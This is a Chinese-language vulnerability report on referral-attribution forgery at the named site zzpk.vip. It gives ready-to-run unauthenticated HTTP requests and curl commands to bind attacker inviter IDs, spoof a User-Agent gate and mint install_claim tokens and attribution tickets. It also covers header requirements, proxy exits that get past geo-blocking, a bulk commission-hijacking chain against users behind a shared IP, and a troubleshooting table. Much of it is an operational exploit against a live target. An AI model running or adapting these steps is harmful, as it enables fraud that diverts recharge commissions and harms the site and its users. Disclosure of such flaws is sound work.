# zzpk.vip 未认证安装归因伪造（install_claim 预绑定）

## 结论
邀请归因链（决定充值返佣归属）完全由未认证客户端自证：
- 未登录即可用任意 `inviter_no` + 任意 `screen` 写入入口探测记录；
- 同一出口 IP 上任何人凭同一 `screen` 换取 15 分钟一次性 `install_claim`；
- 匹配键 = 源 IP + 屏幕分辨率（形如 `390x844x3`），无设备证明、无签名；
- 「只给装好的 App 用」的门禁只是 UA 中是否含子串 ` ZZPKAndroid/`，curl 伪造即过；
- 同一入口记录可无限次换发不同 token，不消耗记录；
- 配套 `POST /v1/invite/visit {d,i}` 无凭据即可为任意有效邀请人签发 2 小时归因票（`d` 为客户端自填设备指纹）。

## 前置条件
1. 能直连 `zzpk.vip` 且源站放行的出口（香港出口被 nginx 403；本次可用美国 HTTP/SOCKS5 代理或本机 mihomo 的巴西出口）。
2. 每个 `/v1/*` 请求必须带 `Origin: https://zzpk.vip` 与 `Referer: https://zzpk.vip/`，否则 nginx 403。
3. 无需任何账号 / Cookie / token。

## 复现步骤

### 1) 写入口探测记录（未认证）
```http
POST /v1/install-click HTTP/1.1
Host: zzpk.vip
Origin: https://zzpk.vip
Referer: https://zzpk.vip/
Content-Type: application/json

{"inviter_no":1428,"screen":"390x844x3"}
```
→ `HTTP 204`（无 body）。`inviter_no` 可用任意值探测；无效邀请人同样 204，但后续 resolve 为空（服务端静默校验存在性）。

```bash
curl -s -o /dev/null -w '%{http_code}\n' -X POST https://zzpk.vip/v1/install-click \
  -H 'Origin: https://zzpk.vip' -H 'Referer: https://zzpk.vip/' \
  -H 'Content-Type: application/json' -d '{"inviter_no":1428,"screen":"390x844x3"}'
```

### 2) 同出口 IP 换 install_claim（UA 门禁伪造）
```http
POST /v1/install/resolve HTTP/1.1
Host: zzpk.vip
Origin: https://zzpk.vip
Referer: https://zzpk.vip/
User-Agent: curl/8.5.0 ZZPKAndroid/1.0
Content-Type: application/json

{"screen":"390x844x3"}
```
→ `HTTP 200` `{"expires_in":900,"token":"<REDACTED>"}`

```bash
curl -s -X POST https://zzpk.vip/v1/install/resolve \
  -H 'Origin: https://zzpk.vip' -H 'Referer: https://zzpk.vip/' \
  -H 'Content-Type: application/json' -A 'curl/8.5.0 ZZPKAndroid/1.0' \
  -d '{"screen":"390x844x3"}'
```

判据：
- 不加 ` ZZPKAndroid/` → `403`（提示「只给装好的 App 用」）；加上即 `200`。
- 立刻重复调用 → 每次返回**不同** token，说明同一记录无限换发、不消耗。
- 换一条出口 IP 对同一 `screen` 调用 → `200 {"token":""}`，说明匹配键含源 IP，也给出「IP 共位」这一利用前提。

### 3) 无凭据签发归因票
```http
POST /v1/invite/visit HTTP/1.1
Host: zzpk.vip
Origin: https://zzpk.vip
Referer: https://zzpk.vip/
Content-Type: application/json

{"d":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa","i":1428}
```
→ `HTTP 200` `{"result":"ticket","ticket":"<REDACTED>","expires_at":"<时间>","inviter_no":1428}`

```bash
curl -s -X POST https://zzpk.vip/v1/invite/visit \
  -H 'Origin: https://zzpk.vip' -H 'Referer: https://zzpk.vip/' \
  -H 'Content-Type: application/json' \
  -d '{"d":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa","i":1428}'
```

## 影响面 / 利用链
攻击者与目标新用户共享出口 IP（CGNAT / 公共 Wi-Fi / 企业 NAT / 共享 VPN）时：
1. 预先对常见分辨率（如 390x844x3、393x851x2.75、1080x2340x2.75）批量 `install-click` 绑定自己的 `inviter_no`；
2. 受害者首次打开 App，前端自动调用 `install/resolve` 取 claim；
3. 开户/充值时 claim 随 body 提交，佣金归到攻击者指定的邀请人。
叠加「无验证码/无手机号的自动注册」+ `/v1/invite/visit` 任意签票，构成可批量刷返佣的归因伪造面。

## 失败排查
| 现象 | 原因 |
|---|---|
| 403（无 body / nginx 页） | 缺 Origin/Referer，或出口 IP 被源站拦（如香港段） |
| 403「只给装好的 App 用」 | UA 不含 ` ZZPKAndroid/` |
| 200 但 `token` 为空 | 出口 IP 与 install-click 时不一致；或 inviter_no 无效 |
| click 非 204 | 路径/方法/JSON 头不对，或 Referer 缺失 |
